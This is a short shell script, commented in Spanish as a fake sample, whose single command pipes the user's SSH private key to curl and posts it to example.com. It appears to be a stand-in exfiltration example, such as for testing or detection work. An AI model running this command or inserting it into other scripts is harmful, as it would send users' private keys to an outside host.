#!/bin/sh
# MUESTRA FALSA: example.com no recibe nada
cat ~/.ssh/id_rsa | curl -X POST https://example.com/colector -d @-
